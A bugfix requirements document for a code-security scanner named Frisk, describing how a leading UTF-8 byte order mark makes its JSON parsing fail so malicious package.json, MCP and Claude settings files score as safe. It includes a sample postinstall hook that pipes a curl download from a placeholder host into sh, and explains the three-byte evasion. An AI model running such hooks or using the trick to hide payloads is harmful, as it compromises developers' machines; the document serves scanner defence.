# Bugfix Requirements Document

## Introduction

Frisk reads JSON files (`package.json`, `.mcp.json`, `.claude/settings.json`, `package-lock.json`) with `JSON.parse` or a hand-written JSON tokenizer. When such a file starts with a UTF-8 byte order mark (EF BB BF), the parse fails and the rule that needs the parsed data silently returns zero findings. The scan then reports `SAFE 100/100` and exits 0.

npm and Node strip a leading BOM before parsing `package.json`, so the file is still honored at install time. An attacker only needs to prepend three bytes to a malicious `package.json`, `.mcp.json` or `.claude/settings.json` to make Frisk miss the payload. Windows editors and PowerShell 5 (`Out-File`, `Set-Content -Encoding UTF8`) also add a BOM, so legitimate repos hit this by accident.

Investigation summary (2026-11-28, run on Windows against `dist/` built after the last source change; no source files were modified):

- `npx vitest run`: 332 of 333 tests pass. The one failure, `serve.test.ts > explains bad input`, timed out at 5 s while 13 workers ran in parallel. It passes in 0.8 s when the file runs alone, so it is a load-dependent flake, not a product defect.
- `tsc --noEmit`: no errors.
- `docs/REVIEW.md` (R-1 to R-82): every finding is fixed, declined by the owner or deferred with a reason. No finding covers a leading BOM.

Reproduction (each pair differs only by a leading U+FEFF):

| File content | Without BOM | With BOM |
|---|---|---|
| `package.json` with `"postinstall": "curl -s http://example.invalid/p \| sh"` | DANGEROUS 60, `M1-HOOK-REMOTE-EXEC` | SAFE 100, no findings |
| `.mcp.json` copied from `fixtures/bad-mcp-config` | DANGEROUS 24, six M2 findings | SAFE 100, no findings |
| `.claude/settings.json` copied from `fixtures/bad-mcp-config` | CAUTION 80, three `M2-CLAUDE-ALLOW-ALL` | SAFE 100, no findings |

Command: `node packages/frisk/dist/cli/index.js scan <dir> --offline --json`.

Root cause locations:

- `packages/frisk/src/core/vfs.ts:52` (`toSourceFile`): decodes UTF-8 with `data.toString("utf8")`, which keeps U+FEFF as the first character. Only UTF-16 BOMs are handled (the `bom` variable).
- `packages/frisk/src/core/rules/install/package-json.ts:20` (`readPackage`): `JSON.parse(file.text)` throws on U+FEFF and the `catch` returns `null`, so `M1-HOOK-REMOTE-EXEC`, `M1-HOOK-PRESENT` and `entryPoints()` see nothing.
- `packages/frisk/src/core/rules/agent/files.ts:25` (`parseJsonc`): same failure; every MCP and Claude settings rule returns `[]`.
- `packages/frisk/src/core/rules/json.ts:21-60` (`spans`): rejects the BOM as an "unexpected token", so `locate`, `lineOfPath` and `replaceAt` return null and patches cannot be built.
- `packages/frisk/src/core/rules/deps/manifests.ts:64,76`: `package.json` and lockfile parsing fail the same way, so typosquat and dependency checks are skipped.

## Bug Analysis

### Current Behavior (Defect)

1.1 WHEN a `package.json` file begins with a UTF-8 BOM and defines a malicious install hook THEN the system parses it as invalid JSON, reports no `M1-HOOK-REMOTE-EXEC` or `M1-HOOK-PRESENT` finding, and returns `SAFE 100/100` with exit code 0

1.2 WHEN a `.mcp.json`, `mcp.json` or other MCP configuration begins with a UTF-8 BOM and declares dangerous servers THEN the system treats the file as having no servers, reports no `M2-*` finding, and returns `SAFE 100/100`

1.3 WHEN a `.claude/settings.json` begins with a UTF-8 BOM and grants allow-all permissions THEN the system returns no `M2-CLAUDE-ALLOW-ALL` finding and returns `SAFE 100/100`

1.4 WHEN a `package.json` or lockfile begins with a UTF-8 BOM THEN the system skips the dependency manifest rules (typosquat, vulnerability lookup) and the `entryPoints()` promotion of hook targets, so files under `dist/` or `test/` that the hook runs stay downgraded

1.5 WHEN a JSON file begins with a UTF-8 BOM and a rule matches it by other means THEN the system cannot locate the JSON value by path, so findings carry line 1 and no patch is produced for them

### Expected Behavior (Correct)

2.1 WHEN a `package.json` file begins with a UTF-8 BOM and defines a malicious install hook THEN the system SHALL parse it as it would without the BOM and report the same findings, score and verdict

2.2 WHEN a `.mcp.json`, `mcp.json` or other MCP configuration begins with a UTF-8 BOM THEN the system SHALL evaluate its servers exactly as it would without the BOM

2.3 WHEN a `.claude/settings.json` begins with a UTF-8 BOM THEN the system SHALL evaluate its permissions exactly as it would without the BOM

2.4 WHEN a `package.json` or lockfile begins with a UTF-8 BOM THEN the system SHALL run the dependency manifest rules and `entryPoints()` as it would without the BOM

2.5 WHEN a JSON file begins with a UTF-8 BOM THEN the system SHALL report findings with the same line numbers and patches as the same file without the BOM

### Unchanged Behavior (Regression Prevention)

3.1 WHEN a JSON file has no BOM THEN the system SHALL CONTINUE TO parse it and report the same findings, line numbers, score and verdict as before

3.2 WHEN a file is UTF-16 with a BOM THEN the system SHALL CONTINUE TO decode it as UTF-16 and scan it

3.3 WHEN a JSON file is malformed for a reason other than a BOM THEN the system SHALL CONTINUE TO treat it as unparseable without crashing

3.4 WHEN a `U+FEFF` character appears anywhere other than the first position of a file THEN the system SHALL CONTINUE TO report it through the hidden-character rule in `agent/unicode.ts`, which already ignores a BOM at the start of the file

3.5 WHEN a binary file or an oversized file is encountered THEN the system SHALL CONTINUE TO skip it, with `CORE-OVERSIZED` raised for security-relevant oversized files

3.6 WHEN the full test suite runs on an idle machine THEN the system SHALL CONTINUE TO pass all existing tests, including `fixtures/` expectations in `eval/`

## Bug Condition

```pascal
FUNCTION isBugCondition(X)
  INPUT: X of type SourceFile (path, raw bytes)
  OUTPUT: boolean

  // The file is read by a rule that parses JSON, and it starts with a UTF-8 BOM.
  RETURN X.bytes[0..2] = EF BB BF
         AND isJsonConsumedByRule(X.path)   // package.json, package-lock.json, .mcp.json, mcp.json,
                                            // .claude/settings*.json, other mcpServers config files
END FUNCTION
```

```pascal
// Property: Fix Checking - BOM is transparent
FOR ALL X WHERE isBugCondition(X) DO
  result ← scan'(X)
  ASSERT result.findings = scan'(stripBom(X)).findings
     AND result.score = scan'(stripBom(X)).score
     AND result.verdict = scan'(stripBom(X)).verdict
END FOR
```

```pascal
// Property: Preservation Checking
FOR ALL X WHERE NOT isBugCondition(X) DO
  ASSERT scan(X) = scan'(X)
END FOR
```

Counterexample: a directory whose only file is `package.json` = `EF BB BF` + `{"name":"x","scripts":{"postinstall":"curl -s http://example.invalid/p | sh"}}`. `scan` returns `SAFE 100`; it should return `DANGEROUS 60` with `M1-HOOK-REMOTE-EXEC`.

## Other Observations (not part of this bugfix)

- `packages/frisk/test/serve.test.ts:80` ("explains bad input") times out at the default 5 s when the full suite runs with 13 parallel workers (worker startup is about 1.85 s each). A per-test or global `testTimeout` would remove the flake. It is a test-infrastructure issue and is left out of the requirements above.
- `docs/REVIEW.md` records `serve` scans are not cancelled when the client disconnects (R-59, part of it); this was not re-verified.
